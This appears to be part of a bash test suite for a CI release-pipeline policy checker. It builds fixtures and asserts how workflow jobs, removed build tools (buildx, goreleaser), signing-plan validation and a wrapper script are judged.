mkr q31; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          unused=ok ref="ghcr.io/o/cache:latest"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n' > "$work/q31/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: an assignment list that sets the reference to a tag is counted as a second assignment" "assigned exactly once" removed "$work/q31"
mkr q32; mkdir -p "$work/q32/$AG/supply-chain"; printf 'import subprocess\nsubprocess.run(\n    ["goreleaser", "build"]\n)\n' > "$work/q32/$AG/supply-chain/pin-age-check.py"
expect caught "AC10 rule 61: a judge file that starts a removed tool over several lines is a finding" "starts a program with a removed tool" removed "$work/q32"
mkr q33; printf 'import subprocess\nsubprocess.run(["goreleaser", "build"])\n' > "$work/q33/bin/chain-release-shape.py"
expect caught "AC10 rule 61: a shape judge that starts a removed tool is a finding (its deny list may name them)" "starts a program with a removed tool" removed "$work/q33"
mkr q34; printf '#!/bin/sh\ndocker buildx version\n' > "$work/q34/bin/retired-build"
expect caught "AC10 rule 61: an extensionless script that names buildx is a reader" "bin/retired-build names" removed "$work/q34"
mkr q11; printf 'DENY = "docker buildx goreleaser"\n' > "$work/q11/bin/chain-release-shape.py"
expect ok "fixture: the deny list of a judge may name the removed tools (it refuses them)" "" removed "$work/q11"
# ---- the real repository ---------------------------------------------------------------
expect ok "the real check-govulncheck and check jobs of release.yml are the Check stage (AC1, REQ-REL-017-AC12: one job on ubuntu-24.04, one witnessed step)" "" stage "$root/.github/workflows/release.yml"
expect ok "AC4, REQ-REL-017-AC12: the real check job installs no image scanner and gets govulncheck from its build job" "" installs "$root/.github/workflows/release.yml" "$root/.github/policy/scanners.json"
expect ok "REQ-REL-017-AC12: the real bin/check-phase.sh dispatches the one phase scanners, which runs only govulncheck" "" script "$root/bin/check-phase.sh"
expect ok "the real sign-check job signs the one runner's one record (AC1, REL-011-AC1, REL-017-AC12)" "" signcheck "$root/.github/workflows/release.yml"
expect ok "the per-chip and per-phase Check files and names are gone from the real repository (AC1)" "" oldcheck "$root"
expect ok "the real bin/witnessed.sh is the one helper with the Witness flags and the KMS signer (rule 68)" "" helper "$root/bin/witnessed.sh"
expect ok "the real chain-records.json has Check's Witness collection and no old acceptance record (rule 66)" "" records "$root/.github/policy/chain-records.json"
expect ok "the real release.yml: check needs check-govulncheck and build-assemble, every Check job needs verify, the release job waits for check, sign and sign-check, no sign-rebuild" "" graph "$root/.github/workflows/release.yml"
job_if() {
  python3 -c 'import sys, yaml; print(yaml.safe_load(open(sys.argv[1]))["jobs"][sys.argv[2]].get("if", ""))' "$1" "$2"
}
snap="\${{ inputs.mode != 'snapshot' }}"
sed 's/^  check:$/  check:\n    if: false/' "$work/release.yml" > "$work/release-if.yml"
sed "s/^  check:\$/  check:\n    if: $snap/" "$work/release.yml" > "$work/release-snap.yml"
if [ "$(job_if "$work/release-snap.yml" check)" = "$snap" ] \
   && [ "$(job_if "$work/release-if.yml" check)" != "$snap" ] \
   && [ "$(job_if "$work/release.yml" check)" != "$snap" ]; then
  ok "AC2 fixture: only the exact snapshot condition on release.yml's check job is accepted, if: false and no if are not"
else
  bad "AC2 the job-level if: probe cannot tell a skippable check job from one that skips only in snapshot mode"
fi
found=$(job_if "$root/.github/workflows/release.yml" check)
if [ "$found" = "$snap" ]; then
  ok "AC2 the real release.yml check job carries exactly the snapshot if: (Release cannot skip Check)"
else
  bad "AC2 the real release.yml check job's if: is not exactly the snapshot condition, found: $found"
fi
sed "s/^  check:\$/  check:\n    if: \${{ always() }}/" "$work/release.yml" > "$work/release-if2.yml"
if [ "$(job_if "$work/release-if2.yml" check)" != "$snap" ]; then ok "AC2 a check job with another if: (always()) is told from the snapshot guard"; else bad "AC2 the snapshot-guard probe takes always() for the snapshot guard"; fi
expect ok "the real check scripts are plain (check-phase.sh is judged by script alone, Q3)" "" plain "$root"/bin/check-scan.sh "$root"/bin/check-govulncheck.py "$root"/bin/check-fips.sh "$root"/bin/check-artifacts.sh "$root"/bin/check-acceptance.sh "$root"/bin/check-guide.sh
expect ok "the real check scripts are listed in chain-scripts.json" "" listed "$root/.github/policy/chain-scripts.json" "$root"
expect ok "the old acceptance stages are gone from the real repository and release.yml" "" removed "$root"
expect ok "the real k8s suite creates its cluster with the node image by digest (AC14)" "" cluster "$root/bin/acceptance-k8s.sh"
expect ok "the real acceptance.yml runs the shared gradle and maven suite scripts (AC5)" "" suites "$root/.github/workflows/acceptance.yml"
expect ok "rule 79 on the real guide: it exists and its cannot-run list is a valid exact-text list (AC7; RED until cache-3f's guide exists)" "" guidelist "$root/docs/verify-release.md"
# ---- REQ-REL-011-AC1: Sign's signing helper takes the four Check steps ----
# signstaged STEP [FINAL]: run bin/witness-sign-staged.sh on a one-record plan
# FINAL replaces the signed path in the plan line
signstaged() {
  # a plan that passes every plan check stops at the missing AWS_ROLE_ARN, before any token is requested
  local step=$1 d; d=$(mktemp -d)
  local final=${2:-$d/signed/ubuntu-24.04/witness-$step/$step-collection.json}
  mkdir -p "$d/staged/ubuntu-24.04/witness-$step" "$d/signed/ubuntu-24.04"
  printf 'x' > "$d/staged/ubuntu-24.04/witness-$step/$step-collection.payload"
  printf '%s\t%s\n' "$d/staged/ubuntu-24.04/witness-$step/$step-collection.payload" "$final" > "$d/staged/ubuntu-24.04/plan.txt"
  (cd "$root" && env -u AWS_ROLE_ARN -u AWS_REGION bash bin/witness-sign-staged.sh "$d/staged/ubuntu-24.04" "$d/signed/ubuntu-24.04" 2>&1 || true)
  rm -rf "$d"
}
for st in scanners acceptance runtime; do
  out=$(signstaged "$st")
  if grep -Fq "AWS_ROLE_ARN is missing" <<< "$out"; then
    msg="REL-011-AC1 witness-sign-staged.sh accepts the Check step $st in a per-chip tree (staged/<runner>) in the plan"
    ok "$msg (it stops later, at the missing AWS role)"
  else
    bad "REL-011-AC1 witness-sign-staged.sh did not accept the Check step $st in a per-chip tree: ${out:0:140}"
  fi
done
out=$(signstaged arm64)
if grep -Fq "unknown step in the plan" <<< "$out" && ! grep -Fq "AWS_ROLE_ARN" <<< "$out"; then ok "REL-011-AC1 witness-sign-staged.sh refuses a Check step arm64 (the chip is not a step), for that reason"; else bad "REL-011-AC1 witness-sign-staged.sh accepted the step arm64: ${out:0:140}"; fi
out=$(signstaged evil)
if grep -Fq "unknown step in the plan" <<< "$out" && ! grep -Fq "AWS_ROLE_ARN" <<< "$out"; then
  ok "REL-011-AC1 witness-sign-staged.sh refuses a step that is not a record step, for that reason"
else
  bad "REL-011-AC1 witness-sign-staged.sh did not refuse an unknown step for its reason: ${out:0:140}"
fi
out=$(signstaged scanners /elsewhere/scanners-collection.json)
if grep -Fq "plan line does not match the staged tree" <<< "$out" && ! grep -Fq "AWS_ROLE_ARN" <<< "$out"; then
  ok "REL-011-AC1 witness-sign-staged.sh refuses a plan line whose signed path is not the fixed one, for that reason"
else
  bad "REL-011-AC1 witness-sign-staged.sh did not refuse a wrong signed path for its reason: ${out:0:140}"
fi
if grep -Fq 'scanners|acceptance|runtime) stage=check' "$root/bin/witness-sign-staged.sh"; then ok "REL-011-AC1 witness-sign-staged.sh verifies a signed Check record under the check stage"; else bad "REL-011-AC1 witness-sign-staged.sh has no check stage for the self-check of a signed Check record"; fi

# REQ-CHAIN-004-AC2: the wrapped script runs as plain bash SCRIPT ARGS, with no timeout wrapper; a fake witness records its arguments
fw="$work/fakewit"; mkdir -p "$fw/bin" "$fw/tmp"
printf '#!/usr/bin/env bash\nprintf "%%s " "$@" > "$FAKE_ARGS"\n' > "$fw/bin/witness"; chmod +x "$fw/bin/witness"
rc=0
(cd "$fw" && PATH="$fw/bin:$PATH" RUNNER_TEMP="$fw/tmp" FAKE_ARGS="$fw/args" \
  bash "$root/bin/witnessed-local.sh" apk x.sh) || rc=$?
if [ "$rc" = 0 ] && grep -Fq -- ' -- bash x.sh ' "$fw/args" && ! grep -Fq -- 'timeout' "$fw/args"; then
  ok "AC2 witnessed-local.sh runs the wrapped script as plain bash SCRIPT ARGS (GitHub's default job time limit bounds a hung step)"
else
  bad "AC2 witnessed-local.sh exit $rc, ran the script under: $(grep -o -- ' -- .*' "$fw/args" 2> /dev/null)"
fi
echo "pass=$pass fail=$failn"
[ "$failn" = 0 ]
